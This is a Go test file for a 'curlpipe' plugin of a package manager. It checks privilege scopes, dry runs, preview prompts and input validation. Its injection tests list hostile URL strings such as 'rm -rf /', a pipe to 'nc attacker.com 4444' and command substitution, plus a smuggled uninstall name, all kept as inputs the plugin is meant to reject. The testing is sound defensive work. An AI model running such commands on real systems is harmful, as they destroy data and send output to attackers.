package main_test

import (
	"context"
	"encoding/json"
	"errors"

	. "github.com/onsi/ginkgo/v2"
	. "github.com/onsi/gomega"

	main "github.com/jameswlane/devex/packages/package-manager-curlpipe"
	sdk "github.com/jameswlane/devex/packages/plugin-sdk"
	"github.com/jameswlane/devex/packages/plugin-sdk/sdktest"
)

var _ = Describe("Curlpipe Package Manager", func() {
	var plugin *main.CurlpipePlugin

	BeforeEach(func() {
		plugin = main.NewCurlpipePlugin()
	})

	Describe("Manifest and Protocol v2", func() {
		It("exposes protocol v2 manifest fields and ScopePrivileges", func() {
			info := plugin.Info()
			Expect(info.APIVersion).To(Equal(sdk.APIVersion))
			Expect(info.Provides).To(Equal([]string{"curlpipe"}))
			// Each item keeps its own install scope, so installs stay per app.
			Expect(info.Capabilities).NotTo(ContainElement(sdk.CapabilityBatchInstall))
			Expect(info.Capabilities).To(ContainElement(sdk.CapabilityDownloadsArtifacts))
			Expect(info.Capabilities).To(ContainElement(sdk.CapabilityRequiresInstalledBinary))
			Expect(info.Roles).To(BeEmpty())
			Expect(info.SupportsDescribe).To(BeTrue())

			Expect(sdk.PluginOperationPrivilege(info, sdk.Request{Command: sdk.CommandInstall})).To(Equal(&sdk.OperationPrivilege{Scope: sdk.ScopeSystem}))
			Expect(sdk.PluginOperationPrivilege(info, sdk.Request{
				Command: sdk.CommandInstall,
				Options: sdk.RequestOptions{Scope: "user"},
			})).To(Equal(&sdk.OperationPrivilege{Scope: sdk.ScopeUser}))
		})

		It("declares curl in Info().Requires", func() {
			Expect(plugin.Info().Requires).To(Equal([]string{"curl"}))
		})

		It("refuses requests with a mismatched api_version", func() {
			req := sdktest.NewRequest(sdk.CommandInstall).
				APIVersion(sdk.APIVersion + 1).
				Item(sdk.PackagesItem{ID: "https://get.docker.com", Packages: []string{"https://get.docker.com"}}).
				Build()
			_, err := sdktest.RunProvider(context.Background(), plugin, req)
			Expect(err).To(HaveOccurred())
			Expect(err.Error()).To(ContainSubstring("API version"))
		})

		It("returns a schema response for the built-in schema command", func() {
			resp, err := sdktest.RunProvider(context.Background(), plugin, sdktest.NewRequest(sdk.CommandSchema).Build())
			Expect(err).NotTo(HaveOccurred())
			Expect(resp.Results).NotTo(BeEmpty())
			// An item without a url is downloaded from its packages or id, so
			// organization policy must see both as URL sources.
			var doc map[string]any
			Expect(json.Unmarshal(resp.Results[0].Data, &doc)).To(Succeed())
			item := doc["properties"].(map[string]any)["item"].(map[string]any)["properties"].(map[string]any)
			for _, field := range []string{"url", "packages", "id"} {
				Expect(item[field]).To(HaveKeyWithValue("x-devex-source", "url"), field)
			}
		})

		It("supports dry_run and describe for batched items without invoking curl or bash", func() {
			recorder := sdktest.NewRecorder(GinkgoT(), "curl", "bash")
			req := sdktest.NewRequest(sdk.CommandInstall).
				Items(
					sdk.PackagesItem{ID: "https://get.docker.com", Packages: []string{"https://get.docker.com"}},
					sdk.PackagesItem{ID: "https://claude.ai/install.sh", Packages: []string{"https://claude.ai/install.sh"}},
					sdk.PackagesItem{ID: "https://tailscale.com/install.sh", Packages: []string{"https://tailscale.com/install.sh"}},
				).
				DryRun(true).
				Build()
			resp, err := sdktest.RunProvider(context.Background(), plugin, req)
			Expect(err).NotTo(HaveOccurred())
			Expect(resp.Results).To(HaveLen(3))
			Expect(resp.Results[0].Status).To(Equal(sdk.StatusPlanned))
			Expect(resp.Results[1].Status).To(Equal(sdk.StatusPlanned))
			Expect(resp.Results[2].Status).To(Equal(sdk.StatusPlanned))

			desc, err := sdktest.DescribeProvider(context.Background(), plugin, req)
			Expect(err).NotTo(HaveOccurred())
			Expect(desc.Validate()).To(Succeed())
			Expect(desc.Actions).To(HaveLen(3))
			Expect(desc.Actions[0].Scope).To(Equal(sdk.ScopeSystem))
			Expect(desc.Actions[1].Scope).To(Equal(sdk.ScopeSystem))
			Expect(desc.Actions[2].Scope).To(Equal(sdk.ScopeSystem))
			Expect(recorder.Calls("curl")).To(BeEmpty())
			Expect(recorder.Calls("bash")).To(BeEmpty())
		})

		// The CLI picks the plugin's privilege from the request scope alone,
		// so only that scope may run a script as the invoking user (#1004).
		Context("when choosing user scope", func() {
			const url = "https://claude.ai/install.sh"

			describeScopes := func(req sdk.Request) []sdk.OperationScope {
				desc, err := sdktest.DescribeProvider(context.Background(), plugin, req)
				Expect(err).NotTo(HaveOccurred())
				scopes := make([]sdk.OperationScope, 0, len(desc.Actions))
				for _, action := range desc.Actions {
					scopes = append(scopes, action.Scope)
				}
				return scopes
			}

			It("runs at user scope when the request scope is user", func() {
				req := sdktest.NewRequest(sdk.CommandInstall).
					Scope("user").
					Item(sdk.PackagesItem{ID: url, Packages: []string{url}}).
					Build()
				Expect(describeScopes(req)).To(Equal([]sdk.OperationScope{sdk.ScopeUser}))
				Expect(sdk.PluginOperationPrivilege(plugin.Info(), req)).To(Equal(&sdk.OperationPrivilege{Scope: sdk.ScopeUser}))
			})

			It("rejects a user item option instead of running it under sudo", func() {
				recorder := sdktest.NewRecorder(GinkgoT(), "curl", "bash")
				req := sdktest.NewRequest(sdk.CommandInstall).
					Item(sdk.PackagesItem{ID: url, Packages: []string{url}, Options: map[string]any{"user": true}}).
					Build()
				_, err := sdktest.DescribeProvider(context.Background(), plugin, req)
				Expect(err).To(MatchError(ContainSubstring("set scope: user on the install option")))
				_, err = sdktest.RunProvider(context.Background(), plugin, req)
				Expect(err).To(MatchError(ContainSubstring("set scope: user on the install option")))
				Expect(recorder.Calls("curl")).To(BeEmpty())
				Expect(recorder.Calls("bash")).To(BeEmpty())
			})

			It("leaves user out of the settings and item schemas, so the CLI rejects it", func() {
				doc := plugin.Schema()
				props := doc["properties"].(map[string]any)
				for _, section := range []string{"settings", "item"} {
					schema := props[section].(map[string]any)
					Expect(schema).To(HaveKeyWithValue("additionalProperties", false), section)
					Expect(schema["properties"]).NotTo(HaveKey("user"), section)
				}
			})

			It("does not document a user flag", func() {
				for _, command := range plugin.Info().Commands {
					Expect(command.Flags).NotTo(HaveKey("user"), command.Name)
				}
			})
		})

		It("returns per-item not_installed for is-installed with exit 0", func() {
			req := sdktest.NewRequest(sdk.CommandIsInstalled).
				Items(
					sdk.PackagesItem{ID: "tool-a", Packages: []string{"tool-a"}},
					sdk.PackagesItem{ID: "tool-b", Packages: []string{"tool-b"}},
				).Build()
			resp, err := sdktest.RunProvider(context.Background(), plugin, req)
			Expect(err).NotTo(HaveOccurred())
			Expect(resp.MissingItems()).To(Equal([]string{"tool-a", "tool-b"}))
		})
	})

	DescribeTable("rejects unexpected names before listing or previewing", func(ctx SpecContext, command string, message string) {
		recorder := sdktest.NewRecorder(GinkgoT(), "curl")
		sdktest.ProvideStdin(GinkgoT(), "n\n")
		req := sdktest.NewRequest(command).Item(sdk.PackagesItem{ID: "https://example.org/a"})
		if command == "preview" {
			req.Item(sdk.PackagesItem{ID: "https://example.org/b"})
		}
		for _, dryRun := range []bool{false, true} {
			_, err := sdktest.RunProvider(ctx, plugin, req.DryRun(dryRun).Build())
			Expect(err).To(MatchError(ContainSubstring(message)))
			Expect(recorder.Calls("curl")).To(BeEmpty())
		}
	},
		Entry("list", sdk.CommandList, "list takes no arguments"),
		Entry("list-trusted", "list-trusted", "list-trusted takes no arguments"),
		Entry("preview", "preview", "preview takes one URL"),
	)

	It("lists trusted domains without names", func(ctx SpecContext) {
		resp, err := sdktest.RunProvider(ctx, plugin, sdktest.NewRequest(sdk.CommandList).Build())
		Expect(err).NotTo(HaveOccurred())
		Expect(resp.Results).To(Equal([]sdk.Result{{Item: "curlpipe", Status: sdk.StatusInstalled}}))
	})

	Describe("preview of an untrusted URL", func() {
		const url = "https://example.org/install.sh"
		req := sdktest.NewRequest("preview").Item(sdk.PackagesItem{ID: url}).Build()
		DescribeTable("skips a declined preview without downloading", func(ctx SpecContext, answer string) {
			recorder := sdktest.NewRecorder(GinkgoT(), "curl")
			sdktest.ProvideStdin(GinkgoT(), answer)
			resp, code, err := sdktest.RunProviderWithIO(ctx, plugin, req, nil, nil)
			Expect(err).NotTo(HaveOccurred())
			Expect(code).To(BeZero())
			Expect(resp.Results).To(Equal([]sdk.Result{{Item: url, Status: sdk.StatusSkipped}}))
			Expect(recorder.Calls("curl")).To(BeEmpty())
		}, Entry("no", "no\n"), Entry("blank line", "\n"), Entry("other answer", "maybe\n"))
		DescribeTable("reports a named item under its name", func(ctx SpecContext, answer string, want sdk.ResultStatus) {
			recorder := sdktest.NewRecorder(GinkgoT(), "curl")
			recorder.Fallback("curl", sdktest.Response{Stdout: "200 "})
			GinkgoT().Setenv("HTTPS_PROXY", "http://proxy.example.org:8080")
			GinkgoT().Setenv("NO_PROXY", "")
			GinkgoT().Setenv("no_proxy", "")
			sdktest.ProvideStdin(GinkgoT(), answer)
			resp, err := sdktest.RunProvider(ctx, plugin, sdktest.NewRequest("preview").Item(map[string]string{"id": "tool", "url": url}).Build())
			Expect(err).NotTo(HaveOccurred())
			Expect(resp.Results).To(Equal([]sdk.Result{{Item: "tool", Status: want}}))
		}, Entry("declined", "no\n", sdk.StatusSkipped), Entry("confirmed", "yes\n", sdk.StatusInstalled))
		It("still fails when stdin cannot be read", func(ctx SpecContext) {
			recorder := sdktest.NewRecorder(GinkgoT(), "curl")
			sdktest.CloseStdin(GinkgoT())
			_, err := sdktest.RunProvider(ctx, plugin, req)
			Expect(err).To(MatchError(ContainSubstring("preview cancelled by user")))
			Expect(recorder.Calls("curl")).To(BeEmpty())
		})
		It("downloads after confirmation", func(ctx SpecContext) {
			recorder := sdktest.NewRecorder(GinkgoT(), "curl")
			recorder.Fallback("curl", sdktest.Response{Stdout: "200 "})
			GinkgoT().Setenv("HTTPS_PROXY", "http://proxy.example.org:8080")
			GinkgoT().Setenv("NO_PROXY", "")
			GinkgoT().Setenv("no_proxy", "")
			sdktest.ProvideStdin(GinkgoT(), "YES\n")
			resp, err := sdktest.RunProvider(ctx, plugin, req)
			Expect(err).NotTo(HaveOccurred())
			Expect(resp.Results).To(Equal([]sdk.Result{{Item: url, Status: sdk.StatusInstalled}}))
			Expect(recorder.Calls("curl")).To(HaveLen(1))
		})
	})

	Describe("Execute", func() {
		Context("with valid commands", func() {
			It("should route list-trusted command correctly", func() {
				_, err := sdktest.RunProvider(context.Background(), plugin, sdktest.NewRequest("list-trusted").Build())
				Expect(err).ToNot(HaveOccurred())
			})

			It("should route uninstall command with ManualRemovalRequiredError", func() {
				req := sdktest.NewRequest(sdk.CommandUninstall).
					Items(
						sdk.PackagesItem{ID: "neovim", Packages: []string{"neovim"}},
						sdk.PackagesItem{ID: "lazydocker", Packages: []string{"lazydocker"}},
					).Build()
				_, err := plugin.ExecuteRequest(context.Background(), req, nil)
				var manual *sdk.ManualRemovalRequiredError
				Expect(errors.As(err, &manual)).To(BeTrue())
				Expect(manual.Applications).To(Equal([]string{"neovim", "lazydocker"}))
				Expect(err).To(MatchError(And(ContainSubstring("neovim"), ContainSubstring("lazydocker"), ContainSubstring("documentation"))))
				Expect(sdk.ExitStatus(err)).NotTo(BeZero())
			})
		})

		Context("with invalid commands", func() {
			It("should return error for unknown command", func() {
				_, err := sdktest.RunProvider(context.Background(), plugin, sdktest.NewRequest("invalid-command").Build())
				Expect(err).To(HaveOccurred())
				Expect(err.Error()).To(ContainSubstring("unknown command"))
			})
		})
	})

	Describe("handleInstall Security", func() {
		Context("with no URLs", func() {
			It("should reject empty URL list", func() {
				_, err := sdktest.RunProvider(context.Background(), plugin, sdktest.NewRequest(sdk.CommandInstall).Build())
				Expect(err).To(HaveOccurred())
				Expect(err.Error()).To(ContainSubstring("no URLs specified"))
			})

			It("should reject settings without URLs", func() {
				_, err := sdktest.RunProvider(context.Background(), plugin, sdktest.NewRequest(sdk.CommandInstall).DryRun(true).Build())
				Expect(err).To(HaveOccurred())
				Expect(err.Error()).To(ContainSubstring("no URLs specified"))

				_, err = sdktest.RunProvider(context.Background(), plugin, sdktest.NewRequest(sdk.CommandInstall).Scope("user").Build())
				Expect(err).To(HaveOccurred())
				Expect(err.Error()).To(ContainSubstring("no URLs specified"))
			})
		})

		Context("with command injection attempts", func() {
			It("should prevent command injection in URLs", func() {
				dangerousURLs := []string{
					"https://evil.com/script.sh; rm -rf /",
					"https://evil.com/script.sh && curl evil.com",
					"https://evil.com/script.sh | nc attacker.com 4444",
					"https://evil.com/script.sh`whoami`",
					"https://evil.com/script.sh$(rm -rf /)",
				}

				for _, url := range dangerousURLs {
					req := sdktest.NewRequest(sdk.CommandInstall).
						Item(sdk.PackagesItem{ID: url, Packages: []string{url}}).Build()
					_, err := sdktest.RunProvider(context.Background(), plugin, req)
					Expect(err).To(HaveOccurred())
				}
			})
		})
	})

	Describe("handleValidateURL", func() {
		Context("with no URLs", func() {
			It("should reject empty URL list", func() {
				_, err := sdktest.RunProvider(context.Background(), plugin, sdktest.NewRequest("validate-url").Build())
				Expect(err).To(HaveOccurred())
				Expect(err.Error()).To(ContainSubstring("no URL specified"))
			})
		})
	})

	Describe("handleUninstall", func() {
		Context("with no applications", func() {
			It("should reject empty application list", func() {
				_, err := sdktest.RunProvider(context.Background(), plugin, sdktest.NewRequest(sdk.CommandUninstall).Build())
				Expect(err).To(HaveOccurred())
				Expect(err.Error()).To(ContainSubstring("no applications specified"))
			})
		})

		Context("application name validation", func() {
			It("should validate application names", func() {
				req := sdktest.NewRequest(sdk.CommandUninstall).
					Item(sdk.PackagesItem{ID: "neovim; echo unsafe", Packages: []string{"neovim; echo unsafe"}}).Build()
				_, err := sdktest.RunProvider(context.Background(), plugin, req)
				Expect(err).To(MatchError(ContainSubstring("invalid application name")))
			})
		})
	})
})
